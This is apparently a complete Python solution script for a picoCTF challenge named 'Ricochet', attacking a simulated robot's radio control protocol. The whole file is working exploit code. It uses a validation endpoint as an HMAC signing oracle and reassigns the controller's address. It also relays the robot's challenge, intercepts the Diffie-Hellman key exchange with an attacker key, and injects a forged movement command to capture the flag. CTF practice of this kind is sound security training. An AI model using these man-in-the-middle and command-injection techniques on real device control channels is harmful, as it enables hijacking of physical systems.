#!/usr/bin/env python3
"""Ricochet - single-shot exploit for fresh instance."""
import requests, json, time, monocypher, os, sys

S = sys.argv[1] if len(sys.argv)>1 else "http://activist-birds.picoctf.net:57270"
RBT, CTL = 0x20, 0x10
rx = lambda: requests.get(S+"/radio_rx").json()
tx = lambda m: requests.post(S+"/radio_tx", json=m)

our_priv = os.urandom(32)
our_pub = monocypher.compute_key_exchange_public_key(our_priv)
our_sec = None

def dec(e,sk):
    k=monocypher.blake2b(sk)[:32]; c,t,n=e.split(";")
    return monocypher.unlock(k,bytes.fromhex(n),bytes.fromhex(t),bytes.fromhex(c))
def enc(p,sk):
    k=monocypher.blake2b(sk)[:32]; n=os.urandom(24)
    t,c=monocypher.lock(k,n,p.encode()); return c.hex()+";"+t.hex()+";"+n.hex()

# 1. Oracle
print("[1] Oracle...")
rx()
ora = {}
for msg in ["south","east","north","west","","get_movement"]:
    rx()
    tx({"msg_type":"validate","src":0xFF,"dst":CTL,"challenge":msg})
    time.sleep(0.12)
    for m in rx():
        if m.get('msg_type')=='ack_validate' and m.get('dst')==0xFF:
            ora[msg]=m['response']
assert len(ora)==6, f"Oracle: {len(ora)}/6"

# 2. Move controller
print("[2] Controller -> 0x99")
rx(); tx({"msg_type":"set_addr","src":0xFF,"dst":CTL,"new_addr":0x99}); time.sleep(0.1)

# 3. Start + relay validate
print("[3] Start & relay...")
rx(); requests.get(S+"/start"); time.sleep(0.4)

v=None
for _ in range(20):
    for m in rx():
        if m.get('msg_type')=='validate' and m.get('dst')==CTL: v=m
    if v: break
    time.sleep(0.15)
if not v: print("[!] No validate"); sys.exit(1)
print(f"  challenge={v['challenge'][:16]}...")
tx({"msg_type":"validate","src":RBT,"dst":0x99,"challenge":v['challenge']})

# 4. MITM DH
print("[4] DH MITM...")
time.sleep(0.4)
kx=None
for _ in range(20):
    for m in rx():
        if m.get('msg_type')=='key_exchange': kx=m
    if kx: break
    time.sleep(0.15)
if not kx: print("[!] No key_exchange"); sys.exit(1)

robot_pub=bytes.fromhex(kx['key'])
tx({"msg_type":"ack_key_exchange","src":CTL,"dst":RBT,"key":our_pub.hex()})
our_sec=monocypher.key_exchange(our_priv,robot_pub)
print(f"  shared={our_sec.hex()[:24]}...")

# 5. Secure channel
print("[5] Secure channel...")
bad=enc(json.dumps({"message":"","nonce":0,"hmac":"0"*128}),our_sec)

for _ in range(60):
    time.sleep(0.15)
    msgs=rx()
    sd=next((m for m in msgs if m.get('msg_type')=='secure_data' and m.get('dst')==CTL),None)
    sq=next((m for m in msgs if m.get('msg_type')=='secure_data_request' and m.get('dst')==CTL),None)

    if sd:
        p=dec(sd['encrypted'],our_sec)
        if p is None: print("[!] DH mismatch!"); sys.exit(1)
        inner=json.loads(p)
        print(f"  robot: '{inner['message']}' nonce={inner['nonce']} hmac_match={inner['hmac']==ora.get('get_movement')}")
        tx({"msg_type":"secure_data_ack","src":CTL,"dst":RBT,"encrypted":bad})
        continue

    if sq:
        print(f"  robot polling for command...")
        cmd="south"
        if cmd in ora:
            payload=json.dumps({"message":cmd,"nonce":0,"hmac":ora[cmd]})
            tx({"msg_type":"secure_data_response","src":CTL,"dst":RBT,"encrypted":enc(payload,our_sec)})
            print(f"  >>> INJECTED '{cmd}'!")
        break

    for m in msgs:
        if m.get('msg_type')=='debug': print(f"  [debug] {m.get('message','')[:100]}")

else:
    print("[!] Timeout")

# 6. Result
time.sleep(4)
s=requests.get(S+"/state").json()
print(f"\n[6] pos={s['pos']} flag='{s['flag']}' running={s['running']}")
print(f"  log: {s['log'][-3:]}")
